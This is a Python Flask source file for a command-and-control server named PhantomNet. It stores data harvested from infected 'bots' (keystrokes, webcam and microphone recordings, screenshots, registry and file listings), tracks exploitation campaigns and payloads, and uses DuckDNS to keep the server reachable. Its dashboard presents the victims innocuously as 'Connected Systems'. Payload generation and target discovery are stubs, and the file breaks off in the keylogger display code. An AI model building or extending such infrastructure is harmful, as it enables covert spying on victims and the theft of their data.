#!/usr/bin/env python3
"""
PhantomNet C2 Server - Clean Edition
Advanced command and control server with legitimate admin panel
"""

import os
import json
import time
import secrets
import logging
import requests
import threading
from datetime import datetime, timedelta
from typing import Dict, List, Optional, Any
from dataclasses import dataclass, asdict

from flask import Flask, request, jsonify, render_template, redirect, url_for, session, flash, send_file
from flask_sqlalchemy import SQLAlchemy
from werkzeug.security import generate_password_hash, check_password_hash
import qrcode
from io import BytesIO

# Configure logging
logging.basicConfig(
    level=logging.INFO,
    format='%(asctime)s - %(levelname)s - %(message)s',
    handlers=[
        logging.FileHandler('phantom.log'),
        logging.StreamHandler()
    ]
)

# Flask app setup
app = Flask(__name__)
app.secret_key = secrets.token_urlsafe(32)
app.config['SQLALCHEMY_DATABASE_URI'] = 'sqlite:///phantom_c2.db'
app.config['SQLALCHEMY_TRACK_MODIFICATIONS'] = False

db = SQLAlchemy(app)

# Database Models
class Admin(db.Model):
    id = db.Column(db.Integer, primary_key=True)
    username = db.Column(db.String(80), unique=True, nullable=False)
    password_hash = db.Column(db.String(120), nullable=False)
    email = db.Column(db.String(120), unique=True, nullable=False)
    created_at = db.Column(db.DateTime, default=datetime.utcnow)
    is_active = db.Column(db.Boolean, default=True)

class Bot(db.Model):
    id = db.Column(db.String(50), primary_key=True)
    ip_address = db.Column(db.String(45))
    hostname = db.Column(db.String(100))
    os_info = db.Column(db.String(100))
    username = db.Column(db.String(100))
    registered_at = db.Column(db.DateTime, default=datetime.utcnow)
    last_seen = db.Column(db.DateTime)
    status = db.Column(db.String(20), default='active')
    capabilities = db.Column(db.Text)  # JSON string
    session_token = db.Column(db.String(100))

class Command(db.Model):
    id = db.Column(db.String(50), primary_key=True)
    bot_id = db.Column(db.String(50), db.ForeignKey('bot.id'), nullable=False)
    command = db.Column(db.Text, nullable=False)
    args = db.Column(db.Text)  # JSON string
    timestamp = db.Column(db.DateTime, default=datetime.utcnow)
    status = db.Column(db.String(20), default='pending')
    result = db.Column(db.Text)

class SystemInfo(db.Model):
    id = db.Column(db.Integer, primary_key=True)
    bot_id = db.Column(db.String(50), db.ForeignKey('bot.id'), nullable=False)
    system_data = db.Column(db.Text)  # JSON string
    timestamp = db.Column(db.DateTime, default=datetime.utcnow)

class NetworkScan(db.Model):
    id = db.Column(db.Integer, primary_key=True)
    bot_id = db.Column(db.String(50), db.ForeignKey('bot.id'), nullable=False)
    scan_data = db.Column(db.Text)  # JSON string
    timestamp = db.Column(db.DateTime, default=datetime.utcnow)

class ProcessList(db.Model):
    id = db.Column(db.Integer, primary_key=True)
    bot_id = db.Column(db.String(50), db.ForeignKey('bot.id'), nullable=False)
    process_data = db.Column(db.Text)  # JSON string
    timestamp = db.Column(db.DateTime, default=datetime.utcnow)

class FileSystem(db.Model):
    id = db.Column(db.Integer, primary_key=True)
    bot_id = db.Column(db.String(50), db.ForeignKey('bot.id'), nullable=False)
    path = db.Column(db.String(500))
    file_data = db.Column(db.Text)  # JSON string
    timestamp = db.Column(db.DateTime, default=datetime.utcnow)

class RegistryData(db.Model):
    id = db.Column(db.Integer, primary_key=True)
    bot_id = db.Column(db.String(50), db.ForeignKey('bot.id'), nullable=False)
    registry_data = db.Column(db.Text)  # JSON string
    timestamp = db.Column(db.DateTime, default=datetime.utcnow)

class Screenshot(db.Model):
    id = db.Column(db.Integer, primary_key=True)
    bot_id = db.Column(db.String(50), db.ForeignKey('bot.id'), nullable=False)
    screenshot_data = db.Column(db.Text)  # Base64 encoded image
    timestamp = db.Column(db.DateTime, default=datetime.utcnow)

class KeyloggerData(db.Model):
    id = db.Column(db.Integer, primary_key=True)
    bot_id = db.Column(db.String(50), db.ForeignKey('bot.id'), nullable=False)
    keystroke_data = db.Column(db.Text)  # JSON string
    timestamp = db.Column(db.DateTime, default=datetime.utcnow)

class WebcamCapture(db.Model):
    id = db.Column(db.Integer, primary_key=True)
    bot_id = db.Column(db.String(50), db.ForeignKey('bot.id'), nullable=False)
    image_data = db.Column(db.Text)  # Base64 encoded image
    timestamp = db.Column(db.DateTime, default=datetime.utcnow)

class MicrophoneCapture(db.Model):
    id = db.Column(db.Integer, primary_key=True)
    bot_id = db.Column(db.String(50), db.ForeignKey('bot.id'), nullable=False)
    audio_data = db.Column(db.Text)  # Base64 encoded audio
    timestamp = db.Column(db.DateTime, default=datetime.utcnow)

class DuckDNSUpdater(db.Model):
    id = db.Column(db.Integer, primary_key=True)
    domain = db.Column(db.String(100), nullable=False)
    token = db.Column(db.String(100), nullable=False)
    last_update = db.Column(db.DateTime)
    is_active = db.Column(db.Boolean, default=True)

# Add advanced C2 models after existing models
class Payload(db.Model):
    id = db.Column(db.Integer, primary_key=True)
    name = db.Column(db.String(100), nullable=False)
    payload_type = db.Column(db.String(50))  # exe, dll, shellcode, etc.
    platform = db.Column(db.String(20))  # windows, linux, macos
    architecture = db.Column(db.String(10))  # x86, x64
    payload_data = db.Column(db.LargeBinary)  # Binary payload
    encryption_key = db.Column(db.String(100))
    created_at = db.Column(db.DateTime, default=datetime.utcnow)
    is_active = db.Column(db.Boolean, default=True)

class Target(db.Model):
    id = db.Column(db.Integer, primary_key=True)
    ip_address = db.Column(db.String(45))
    hostname = db.Column(db.String(100))
    os_info = db.Column(db.String(100))
    open_ports = db.Column(db.Text)  # JSON string
    vulnerabilities = db.Column(db.Text)  # JSON string
    services = db.Column(db.Text)  # JSON string
    discovered_at = db.Column(db.DateTime, default=datetime.utcnow)
    status = db.Column(db.String(20), default='discovered')  # discovered, exploited, failed
    exploitation_method = db.Column(db.String(50))
    notes = db.Column(db.Text)

class Campaign(db.Model):
    id = db.Column(db.Integer, primary_key=True)
    name = db.Column(db.String(100), nullable=False)
    description = db.Column(db.Text)
    payload_id = db.Column(db.Integer, db.ForeignKey('payload.id'))
    target_criteria = db.Column(db.Text)  # JSON string
    status = db.Column(db.String(20), default='active')  # active, paused, completed
    created_at = db.Column(db.DateTime, default=datetime.utcnow)
    targets_discovered = db.Column(db.Integer, default=0)
    targets_exploited = db.Column(db.Integer, default=0)
    success_rate = db.Column(db.Float, default=0.0)

class Exploit(db.Model):
    id = db.Column(db.Integer, primary_key=True)
    name = db.Column(db.String(100), nullable=False)
    exploit_type = db.Column(db.String(50))  # rce, lfi, sqli, etc.
    target_platform = db.Column(db.String(20))
    cve_id = db.Column(db.String(20))
    exploit_code = db.Column(db.Text)
    success_rate = db.Column(db.Float, default=0.0)
    is_active = db.Column(db.Boolean, default=True)

class Task(db.Model):
    id = db.Column(db.String(50), primary_key=True)
    bot_id = db.Column(db.String(50), db.ForeignKey('bot.id'), nullable=False)
    task_type = db.Column(db.String(50))  # execute, download, upload, scan, etc.
    command = db.Column(db.Text, nullable=False)
    args = db.Column(db.Text)  # JSON string
    payload_id = db.Column(db.Integer, db.ForeignKey('payload.id'))
    created_at = db.Column(db.DateTime, default=datetime.utcnow)
    status = db.Column(db.String(20), default='pending')  # pending, running, completed, failed
    result = db.Column(db.Text)
    execution_time = db.Column(db.Float)  # seconds
    output = db.Column(db.Text)  # command output
    error = db.Column(db.Text)  # error message if failed

# Create database tables
with app.app_context():
    db.create_all()
    
    # Create default admin if not exists
    if not Admin.query.filter_by(username='admin').first():
        admin = Admin(
            username='admin',
            password_hash=generate_password_hash('phantom_admin_2024'),
            email='admin@phantomnet.com'
        )
        db.session.add(admin)
        db.session.commit()

    # Initialize DuckDNS configuration
    if not DuckDNSUpdater.query.first():
        duckdns = DuckDNSUpdater(
            domain='your-domain',
            token='your-token',
            is_active=False
        )
        db.session.add(duckdns)
        db.session.commit()

class PhantomC2Server:
    def __init__(self, host='0.0.0.0', port=8443):
        self.host = host
        self.port = port
        self.bots: Dict[str, Bot] = {}
        self.commands: Dict[str, Command] = {}
        self.master_key = secrets.token_urlsafe(32)
        self.session_tokens = {}
        self.active_campaigns = {}
        self.exploit_modules = {}
        self.target_discovery = TargetDiscovery()
        self.payload_generator = PayloadGenerator()
        self.threat_intelligence = ThreatIntelligence()

    def generate_session_token(self, bot_id: str) -> str:
        """Generate secure session token for bot"""
        token = secrets.token_urlsafe(32)
        expires = datetime.now() + timedelta(hours=24)
        return token

    def verify_session_token(self, token: str) -> Optional[str]:
        """Verify session token and return bot_id if valid"""
        bot = Bot.query.filter_by(session_token=token).first()
        if bot and bot.last_seen and (datetime.now() - bot.last_seen).seconds < 86400:
            return bot.id
        return None

    def update_duckdns(self):
        """Update DuckDNS domain with current IP"""
        try:
            duckdns_config = DuckDNSUpdater.query.filter_by(is_active=True).first()
            if not duckdns_config:
                return False
            
            # Get current public IP
            ip_response = requests.get('https://api.ipify.org?format=json')
            current_ip = ip_response.json()['ip']
            
            # Update DuckDNS
            update_url = f"https://www.duckdns.org/update?domains={duckdns_config.domain}&token={duckdns_config.token}&ip={current_ip}"
            response = requests.get(update_url)
            
            if response.text == 'OK':
                duckdns_config.last_update = datetime.now()
                db.session.commit()
                logging.info(f"DuckDNS updated successfully: {duckdns_config.domain} -> {current_ip}")
                return True
            else:
                logging.error(f"DuckDNS update failed: {response.text}")
                return False
                
        except Exception as e:
            logging.error(f"DuckDNS update error: {e}")
            return False

# Advanced C2 Classes
class TargetDiscovery:
    def __init__(self):
        self.discovery_methods = [
            self.scan_shodan,
            self.scan_censys,
            self.scan_network,
            self.scan_dns
        ]
    
    def discover_targets(self, criteria):
        targets = []
        for method in self.discovery_methods:
            try:
                method_targets = method(criteria)
                targets.extend(method_targets)
            except Exception as e:
                logging.error(f"Discovery method failed: {e}")
        return list(set(targets))
    
    def scan_shodan(self, criteria):
        # Shodan API integration for target discovery
        targets = []
        try:
            # Implementation would use Shodan API
            pass
        except Exception as e:
            logging.error(f"Shodan scan failed: {e}")
        return targets
    
    def scan_censys(self, criteria):
        # Censys API integration
        targets = []
        try:
            # Implementation would use Censys API
            pass
        except Exception as e:
            logging.error(f"Censys scan failed: {e}")
        return targets
    
    def scan_network(self, criteria):
        # Network scanning for targets
        targets = []
        try:
            # Implementation for network scanning
            pass
        except Exception as e:
            logging.error(f"Network scan failed: {e}")
        return targets
    
    def scan_dns(self, criteria):
        # DNS enumeration for targets
        targets = []
        try:
            # Implementation for DNS enumeration
            pass
        except Exception as e:
            logging.error(f"DNS scan failed: {e}")
        return targets

class PayloadGenerator:
    def __init__(self):
        self.payload_templates = {
            'windows': self.generate_windows_payload,
            'linux': self.generate_linux_payload,
            'macos': self.generate_macos_payload
        }
    
    def generate_payload(self, platform, architecture, payload_type='exe'):
        if platform in self.payload_templates:
            return self.payload_templates[platform](architecture, payload_type)
        return None
    
    def generate_windows_payload(self, architecture, payload_type):
        # Generate Windows payload
        payload_data = b'# Windows payload data would be generated here'
        return {
            'data': payload_data,
            'type': payload_type,
            'platform': 'windows',
            'architecture': architecture
        }
    
    def generate_linux_payload(self, architecture, payload_type):
        # Generate Linux payload
        payload_data = b'# Linux payload data would be generated here'
        return {
            'data': payload_data,
            'type': payload_type,
            'platform': 'linux',
            'architecture': architecture
        }
    
    def generate_macos_payload(self, architecture, payload_type):
        # Generate macOS payload
        payload_data = b'# macOS payload data would be generated here'
        return {
            'data': payload_data,
            'type': payload_type,
            'platform': 'macos',
            'architecture': architecture
        }

class ThreatIntelligence:
    def __init__(self):
        self.intel_sources = [
            'virustotal',
            'abuseipdb',
            'alienvault'
        ]
    
    def check_target_reputation(self, target_ip):
        reputation_score = 0
        for source in self.intel_sources:
            try:
                score = self._check_source(source, target_ip)
                reputation_score += score
            except Exception as e:
                logging.error(f"Intel source failed: {e}")
        return reputation_score / len(self.intel_sources) if self.intel_sources else 0
    
    def _check_source(self, source, target_ip):
        # Implementation for checking threat intelligence sources
        return 0.5  # Default neutral score

# Global server instance
server = PhantomC2Server()

# Routes
@app.route('/')
def index():
    if 'admin_logged_in' in session:
        return redirect(url_for('admin_dashboard'))
    return redirect(url_for('admin_login'))

@app.route('/admin/login', methods=['GET', 'POST'])
def admin_login():
    if request.method == 'POST':
        username = request.form['username']
        password = request.form['password']
        
        admin = Admin.query.filter_by(username=username).first()
        if admin and check_password_hash(admin.password_hash, password):
            session['admin_logged_in'] = True
            session['admin_id'] = admin.id
            return redirect(url_for('admin_dashboard'))
        else:
            flash('Invalid credentials', 'error')
    
    return render_template('admin/login.html')

@app.route('/admin/dashboard')
def admin_dashboard():
    if 'admin_logged_in' not in session:
        return redirect(url_for('admin_login'))
    
    # Get statistics
    total_bots = Bot.query.count()
    active_bots = Bot.query.filter_by(status='active').count()
    recent_commands = Command.query.order_by(Command.timestamp.desc()).limit(10).all()
    total_targets = Target.query.count()
    total_campaigns = Campaign.query.count()
    total_payloads = Payload.query.count()
    total_tasks = Task.query.count()
    completed_tasks = Task.query.filter_by(status='completed').count()
    failed_tasks = Task.query.filter_by(status='failed').count()
    
    # Get all bots for the dashboard
    bots = Bot.query.order_by(Bot.last_seen.desc()).all()
    
    # Get latest data for each bot
    bot_data = {}
    for bot in bots:
        system_info = SystemInfo.query.filter_by(bot_id=bot.id).order_by(SystemInfo.timestamp.desc()).first()
        network_scan = NetworkScan.query.filter_by(bot_id=bot.id).order_by(NetworkScan.timestamp.desc()).first()
        process_list = ProcessList.query.filter_by(bot_id=bot.id).order_by(ProcessList.timestamp.desc()).first()
        file_system = FileSystem.query.filter_by(bot_id=bot.id).order_by(FileSystem.timestamp.desc()).first()
        registry_data = RegistryData.query.filter_by(bot_id=bot.id).order_by(RegistryData.timestamp.desc()).first()
        screenshots = Screenshot.query.filter_by(bot_id=bot.id).order_by(Screenshot.timestamp.desc()).limit(5).all()
        keylogger_data = KeyloggerData.query.filter_by(bot_id=bot.id).order_by(KeyloggerData.timestamp.desc()).limit(5).all()
        webcam_captures = WebcamCapture.query.filter_by(bot_id=bot.id).order_by(WebcamCapture.timestamp.desc()).limit(5).all()
        microphone_captures = MicrophoneCapture.query.filter_by(bot_id=bot.id).order_by(MicrophoneCapture.timestamp.desc()).limit(5).all()
        
        bot_data[bot.id] = {
            'system_info': system_info,
            'network_scan': network_scan,
            'process_list': process_list,
            'file_system': file_system,
            'registry_data': registry_data,
            'screenshots': screenshots,
            'keylogger_data': keylogger_data,
            'webcam_captures': webcam_captures,
            'microphone_captures': microphone_captures
        }
    
    # DuckDNS configuration
    duckdns_config = DuckDNSUpdater.query.first()
    
    # Get advanced C2 data
    targets = Target.query.order_by(Target.discovered_at.desc()).limit(10).all()
    campaigns = Campaign.query.order_by(Campaign.created_at.desc()).limit(5).all()
    payloads = Payload.query.order_by(Payload.created_at.desc()).limit(5).all()
    recent_tasks = Task.query.order_by(Task.created_at.desc()).limit(10).all()
    
    # Generate comprehensive HTML dashboard
    html = f"""
    <!DOCTYPE html>
    <html lang="en">
    <head>
        <meta charset="UTF-8">
        <meta name="viewport" content="width=device-width, initial-scale=1.0">
        <title>PhantomNet Admin Dashboard</title>
        <link href="https://cdn.jsdelivr.net/npm/bootstrap@5.1.3/dist/css/bootstrap.min.css" rel="stylesheet">
        <link href="https://cdnjs.cloudflare.com/ajax/libs/font-awesome/6.0.0/css/all.min.css" rel="stylesheet">
        <style>
            .sidebar {{
                min-height: 100vh;
                background: linear-gradient(135deg, #667eea 0%, #764ba2 100%);
            }}
            .sidebar .nav-link {{
                color: rgba(255,255,255,0.8);
                padding: 12px 20px;
                margin: 2px 0;
                border-radius: 8px;
                transition: all 0.3s ease;
            }}
            .sidebar .nav-link:hover, .sidebar .nav-link.active {{
                color: white;
                background: rgba(255,255,255,0.1);
                transform: translateX(5px);
            }}
            .main-content {{
                background: #f8f9fa;
                min-height: 100vh;
            }}
            .card {{
                border: none;
                border-radius: 15px;
                box-shadow: 0 4px 6px rgba(0,0,0,0.1);
                transition: transform 0.3s ease;
            }}
            .card:hover {{
                transform: translateY(-5px);
            }}
            .stat-card {{
                background: linear-gradient(135deg, #667eea 0%, #764ba2 100%);
                color: white;
            }}
            .stat-card .icon {{
                font-size: 2.5rem;
                opacity: 0.8;
            }}
            .feature-section {{
                background: white;
                border-radius: 15px;
                padding: 25px;
                margin-bottom: 20px;
                box-shadow: 0 4px 6px rgba(0,0,0,0.1);
            }}
            .feature-icon {{
                width: 60px;
                height: 60px;
                background: linear-gradient(135deg, #667eea 0%, #764ba2 100%);
                border-radius: 50%;
                display: flex;
                align-items: center;
                justify-content: center;
                color: white;
                font-size: 1.5rem;
                margin-bottom: 15px;
            }}
            .bot-card {{
                background: white;
                border-radius: 10px;
                padding: 20px;
                margin-bottom: 20px;
                border-left: 4px solid #667eea;
            }}
            .data-section {{
                background: #f8f9fa;
                border-radius: 8px;
                padding: 15px;
                margin-top: 15px;
            }}
            .progress-custom {{
                height: 8px;
                border-radius: 4px;
                background: #e9ecef;
            }}
            .progress-custom .progress-bar {{
                border-radius: 4px;
            }}
            .screenshot-img, .webcam-img {{
                max-width: 100%;
                border-radius: 8px;
                box-shadow: 0 2px 4px rgba(0,0,0,0.1);
                cursor: pointer;
            }}
            .keystroke-data {{
                background: white;
                border-radius: 8px;
                padding: 10px;
                font-family: 'Courier New', monospace;
                font-size: 0.9rem;
                max-height: 200px;
                overflow-y: auto;
            }}
        </style>
    </head>
    <body>
        <div class="container-fluid">
            <div class="row">
                <!-- Sidebar -->
                <div class="col-md-3 col-lg-2 sidebar p-0">
                    <div class="p-4">
                        <h4 class="text-white mb-4">
                            <i class="fas fa-ghost me-2"></i>
                            PhantomNet
                        </h4>
                        <nav class="nav flex-column">
                            <a class="nav-link active" href="#dashboard">
                                <i class="fas fa-tachometer-alt me-2"></i>
                                Dashboard
                            </a>
                            <a class="nav-link" href="#systems">
                                <i class="fas fa-robot me-2"></i>
                                Connected Systems
                            </a>
                            <a class="nav-link" href="#duckdns">
                                <i class="fas fa-globe me-2"></i>
                                DuckDNS Configuration
                            </a>
                            <hr class="text-white-50">
                            <a class="nav-link" href="/admin/logout">
                                <i class="fas fa-sign-out-alt me-2"></i>
                                Logout
                            </a>
                        </nav>
                    </div>
                </div>

                <!-- Main Content -->
                <div class="col-md-9 col-lg-10 main-content p-4">
                    <div class="d-flex justify-content-between align-items-center mb-4">
                        <h2><i class="fas fa-tachometer-alt me-2"></i>System Monitoring Dashboard</h2>
                        <span class="text-muted">{datetime.now().strftime('%Y-%m-%d %H:%M:%S')}</span>
                    </div>

                    <!-- Statistics Cards -->
                    <div class="row mb-4">
                        <div class="col-md-4">
                            <div class="card stat-card">
                                <div class="card-body">
                                    <div class="d-flex justify-content-between">
                                        <div>
                                            <h3 class="mb-0">{total_bots}</h3>
                                            <p class="mb-0">Total Systems</p>
                                        </div>
                                        <div class="icon">
                                            <i class="fas fa-robot"></i>
                                        </div>
                                    </div>
                                </div>
                            </div>
                        </div>
                        <div class="col-md-4">
                            <div class="card stat-card">
                                <div class="card-body">
                                    <div class="d-flex justify-content-between">
                                        <div>
                                            <h3 class="mb-0">{active_bots}</h3>
                                            <p class="mb-0">Active Systems</p>
                                        </div>
                                        <div class="icon">
                                            <i class="fas fa-wifi"></i>
                                        </div>
                                    </div>
                                </div>
                            </div>
                        </div>
                        <div class="col-md-3">
                            <div class="card stat-card">
                                <div class="card-body">
                                    <div class="d-flex justify-content-between">
                                        <div>
                                            <h3 class="mb-0">{len(recent_commands)}</h3>
                                            <p class="mb-0">Recent Commands</p>
                                        </div>
                                        <div class="icon">
                                            <i class="fas fa-terminal"></i>
                                        </div>
                                    </div>
                                </div>
                            </div>
                        </div>
                        <div class="col-md-3">
                            <div class="card stat-card">
                                <div class="card-body">
                                    <div class="d-flex justify-content-between">
                                        <div>
                                            <h3 class="mb-0">{total_targets}</h3>
                                            <p class="mb-0">Discovered Targets</p>
                                        </div>
                                        <div class="icon">
                                            <i class="fas fa-crosshairs"></i>
                                        </div>
                                    </div>
                                </div>
                            </div>
                        </div>
                        <div class="col-md-3">
                            <div class="card stat-card">
                                <div class="card-body">
                                    <div class="d-flex justify-content-between">
                                        <div>
                                            <h3 class="mb-0">{total_campaigns}</h3>
                                            <p class="mb-0">Active Campaigns</p>
                                        </div>
                                        <div class="icon">
                                            <i class="fas fa-rocket"></i>
                                        </div>
                                    </div>
                                </div>
                            </div>
                        </div>
                        <div class="col-md-3">
                            <div class="card stat-card">
                                <div class="card-body">
                                    <div class="d-flex justify-content-between">
                                        <div>
                                            <h3 class="mb-0">{total_payloads}</h3>
                                            <p class="mb-0">Generated Payloads</p>
                                        </div>
                                        <div class="icon">
                                            <i class="fas fa-bomb"></i>
                                        </div>
                                    </div>
                                </div>
                            </div>
                        </div>
                    </div>

                    <!-- Connected Systems Section -->
                    <div id="systems" class="mb-5">
                        <h3 class="mb-4"><i class="fas fa-robot me-2"></i>Connected Systems</h3>
                        {_generate_bots_section(bots, bot_data)}
                    </div>

                    <!-- Advanced C2 Operations Section -->
                    <div id="c2-operations" class="mb-5">
                        <h3 class="mb-4"><i class="fas fa-crosshairs me-2"></i>Advanced C2 Operations</h3>
                        {_generate_c2_operations_section(targets, campaigns, payloads, recent_tasks)}
                    </div>

                    <!-- DuckDNS Configuration Section -->
                    <div id="duckdns" class="mb-5">
                        <h3 class="mb-4"><i class="fas fa-globe me-2"></i>DuckDNS Configuration</h3>
                        {_generate_duckdns_section(duckdns_config)}
                    </div>

                    <!-- Recent Commands -->
                    {_generate_recent_commands_section(recent_commands)}
                </div>
            </div>
        </div>

        <!-- Modal for full-size images -->
        <div class="modal fade" id="imageModal" tabindex="-1">
            <div class="modal-dialog modal-xl">
                <div class="modal-content">
                    <div class="modal-header">
                        <h5 class="modal-title">Image View</h5>
                        <button type="button" class="btn-close" data-bs-dismiss="modal"></button>
                    </div>
                    <div class="modal-body text-center">
                        <img id="modalImage" src="" class="img-fluid" alt="Image">
                    </div>
                </div>
            </div>
        </div>

        <script src="https://cdn.jsdelivr.net/npm/bootstrap@5.1.3/dist/js/bootstrap.bundle.min.js"></script>
        <script>
            function openImage(src) {{
                document.getElementById('modalImage').src = src;
                new bootstrap.Modal(document.getElementById('imageModal')).show();
            }}
            
            function downloadAudio(base64Data, filename) {{
                const link = document.createElement('a');
                link.href = 'data:audio/wav;base64,' + base64Data;
                link.download = 'audio_' + filename + '.wav';
                document.body.appendChild(link);
                link.click();
                document.body.removeChild(link);
            }}
            
            // Auto-refresh dashboard every 30 seconds
            setTimeout(function() {{
                location.reload();
            }}, 30000);
        </script>
    </body>
    </html>
    """
    
    return html

def _generate_bots_section(bots, bot_data):
    """Generate HTML for bots section"""
    if not bots:
        return """
        <div class="text-center py-5">
            <i class="fas fa-robot fa-3x text-muted mb-3"></i>
            <h4 class="text-muted">No Systems Connected</h4>
            <p class="text-muted">No systems are currently connected to the monitoring platform.</p>
        </div>
        """
    
    html = ""
    for bot in bots:
        data = bot_data.get(bot.id, {})
        capabilities = json.loads(bot.capabilities) if bot.capabilities else {}
        
        html += f"""
        <div class="bot-card">
            <div class="row">
                <div class="col-md-8">
                    <h5><i class="fas fa-desktop me-2"></i>{bot.hostname or bot.id}</h5>
                    <p class="text-muted mb-2">
                        <strong>IP:</strong> {bot.ip_address} | 
                        <strong>OS:</strong> {bot.os_info} | 
                        <strong>User:</strong> {bot.username}
                    </p>
                    <p class="text-muted mb-2">
                        <strong>Registered:</strong> {bot.registered_at.strftime('%Y-%m-%d %H:%M:%S')} | 
                        <strong>Last Seen:</strong> {bot.last_seen.strftime('%Y-%m-%d %H:%M:%S') if bot.last_seen else 'Never'}
                    </p>
                    <div class="mb-2">
                        {_generate_capabilities_badges(capabilities)}
                    </div>
                </div>
                <div class="col-md-4 text-end">
                    <span class="badge bg-{'success' if bot.status == 'active' else 'secondary'}">{bot.status.title()}</span>
                </div>
            </div>
            
            {_generate_bot_data_sections(bot.id, data)}
        </div>
        """
    
    return html

def _generate_capabilities_badges(capabilities):
    """Generate capability badges"""
    badges = []
    for capability, enabled in capabilities.items():
        if enabled:
            badge_class = "bg-success" if capability in ['system_info', 'network_scan', 'process_list'] else "bg-info"
            badges.append(f'<span class="badge {badge_class} me-1">{capability.replace("_", " ").title()}</span>')
    return "".join(badges)

def _generate_bot_data_sections(bot_id, data):
    """Generate data sections for a bot"""
    html = ""
    
    # System Information
    if data.get('system_info'):
        system_data = json.loads(data['system_info'].system_data)
        html += _generate_system_info_section(system_data)
    
    # Network Scan
    if data.get('network_scan'):
        scan_data = json.loads(data['network_scan'].scan_data)
        html += _generate_network_scan_section(scan_data)
    
    # Process List
    if data.get('process_list'):
        process_data = json.loads(data['process_list'].process_data)
        html += _generate_process_list_section(process_data)
    
    # File System
    if data.get('file_system'):
        file_data = json.loads(data['file_system'].file_data)
        html += _generate_file_system_section(file_data)
    
    # Registry Data
    if data.get('registry_data'):
        registry_data = json.loads(data['registry_data'].registry_data)
        html += _generate_registry_section(registry_data)
    
    # Screenshots
    if data.get('screenshots'):
        html += _generate_screenshots_section(data['screenshots'])
    
    # Keylogger Data
    if data.get('keylogger_data'):
        html += _generate_keylogger_section(data['keylogger_data'])
    
    # Webcam Captures
    if data.get('webcam_captures'):
        html += _generate_webcam_section(data['webcam_captures'])
    
    # Microphone Captures
    if data.get('microphone_captures'):
        html += _generate_microphone_section(data['microphone_captures'])
    
    return html

def _generate_system_info_section(system_data):
    """Generate system information section"""
    memory_usage = ((system_data.get('memory_total', 0) - system_data.get('memory_available', 0)) / system_data.get('memory_total', 1) * 100) if system_data.get('memory_total') else 0
    
    return f"""
    <div class="data-section">
        <h6><i class="fas fa-info-circle me-2"></i>System Information</h6>
        <div class="row">
            <div class="col-md-6">
                <p><strong>Hostname:</strong> {system_data.get('hostname', 'N/A')}</p>
                <p><strong>OS:</strong> {system_data.get('os', 'N/A')} {system_data.get('os_version', '')}</p>
                <p><strong>Architecture:</strong> {system_data.get('architecture', 'N/A')}</p>
                <p><strong>Processor:</strong> {system_data.get('processor', 'N/A')}</p>
            </div>
            <div class="col-md-6">
                <p><strong>Memory Usage:</strong> {memory_usage:.1f}%</p>
                <div class="progress-custom">
                    <div class="progress-bar bg-{'success' if memory_usage < 70 else 'warning' if memory_usage < 90 else 'danger'}" 
                         style="width: {memory_usage}%"></div>
                </div>
                <p><strong>Total Memory:</strong> {(system_data.get('memory_total', 0) / 1024 / 1024 / 1024):.2f} GB</p>
                <p><strong>Available Memory:</strong> {(system_data.get('memory_available', 0) / 1024 / 1024 / 1024):.2f} GB</p>
            </div>
        </div>
    </div>
    """

def _generate_network_scan_section(scan_data):
    """Generate network scan section"""
    devices = scan_data.get('network_devices', [])
    if not devices:
        return """
        <div class="data-section">
            <h6><i class="fas fa-network-wired me-2"></i>Network Scan</h6>
            <p class="text-muted">No network devices found</p>
        </div>
        """
    
    devices_html = ""
    for device in devices[:5]:  # Show first 5 devices
        devices_html += f"""
        <div class="mb-2">
            <strong>{device.get('ip', 'N/A')}</strong>
            {f"({device.get('hostname', '')})" if device.get('hostname') else ''}
            {f"<span class='badge bg-success ms-2'>{len(device.get('open_ports', []))} ports</span>" if device.get('open_ports') else ''}
        </div>
        """
    
    return f"""
    <div class="data-section">
        <h6><i class="fas fa-network-wired me-2"></i>Network Scan</h6>
        <p><strong>Local IP:</strong> {scan_data.get('local_ip', 'N/A')}</p>
        <p><strong>Devices Found:</strong> {len(devices)}</p>
        {devices_html}
    </div>
    """

def _generate_process_list_section(process_data):
    """Generate process list section"""
    processes = process_data.get('processes', [])
    if not processes:
        return """
        <div class="data-section">
            <h6><i class="fas fa-tasks me-2"></i>Process List</h6>
            <p class="text-muted">No process data available</p>
        </div>
        """
    
    processes_html = ""
    for process in processes[:10]:  # Show first 10 processes
        cpu_percent = process.get('cpu_percent', 0)
        memory_percent = process.get('memory_percent', 0)
        processes_html += f"""
        <div class="mb-2">
            <strong>{process.get('name', 'N/A')}</strong> (PID: {process.get('pid', 'N/A')})
            <div class="small text-muted">
                CPU: {cpu_percent:.1f}% | Memory: {memory_percent:.1f}% | User: {process.get('username', 'N/A')}
            </div>
        </div>
        """
    
    return f"""
    <div class="data-section">
        <h6><i class="fas fa-tasks me-2"></i>Process List</h6>
        <p><strong>Total Processes:</strong> {len(processes)}</p>
        {processes_html}
    </div>
    """

def _generate_file_system_section(file_data):
    """Generate file system section"""
    return f"""
    <div class="data-section">
        <h6><i class="fas fa-folder me-2"></i>File System</h6>
        <p><strong>Path:</strong> {file_data.get('path', 'N/A')}</p>
        <p><strong>Type:</strong> {'File' if file_data.get('is_file') else 'Directory' if file_data.get('is_dir') else 'Unknown'}</p>
        {f"<p><strong>Size:</strong> {file_data.get('size', 'N/A')} bytes</p>" if file_data.get('size') else ''}
        {f"<p><strong>Permissions:</strong> {file_data.get('permissions', 'N/A')}</p>" if file_data.get('permissions') else ''}
    </div>
    """

def _generate_registry_section(registry_data):
    """Generate registry section"""
    keys = list(registry_data.get('registry_data', {}).keys())
    return f"""
    <div class="data-section">
        <h6><i class="fas fa-database me-2"></i>Registry Data</h6>
        <p><strong>Registry Keys:</strong> {len(keys)}</p>
        {f"<p><strong>Keys:</strong> {', '.join(keys[:5])}{'...' if len(keys) > 5 else ''}</p>" if keys else '<p class="text-muted">No registry data available</p>'}
    </div>
    """

def _generate_screenshots_section(screenshots):
    """Generate screenshots section"""
    screenshots_html = ""
    for screenshot in screenshots:
        screenshots_html += f"""
        <div class="col-md-4 mb-3">
            <img src="data:image/png;base64,{screenshot.screenshot_data}" 
                 class="screenshot-img" 
                 alt="Screenshot"
                 onclick="openImage(this.src)">
            <div class="small text-muted mt-1">{screenshot.timestamp.strftime('%Y-%m-%d %H:%M:%S')}</div>
        </div>
        """
    
    return f"""
    <div class="data-section">
        <h6><i class="fas fa-camera me-2"></i>Screenshots</h6>
        <div class="row">
            {screenshots_html}
        </div>
    </div>
    """

def _generate_keylogger_section(keylogger_data):
    """Generate keylogger section"""
    keystrokes_html = ""
    for entry in keylogger_data:
        data = json.loads(entry.keystroke_data)
        keystrokes_html += f"""
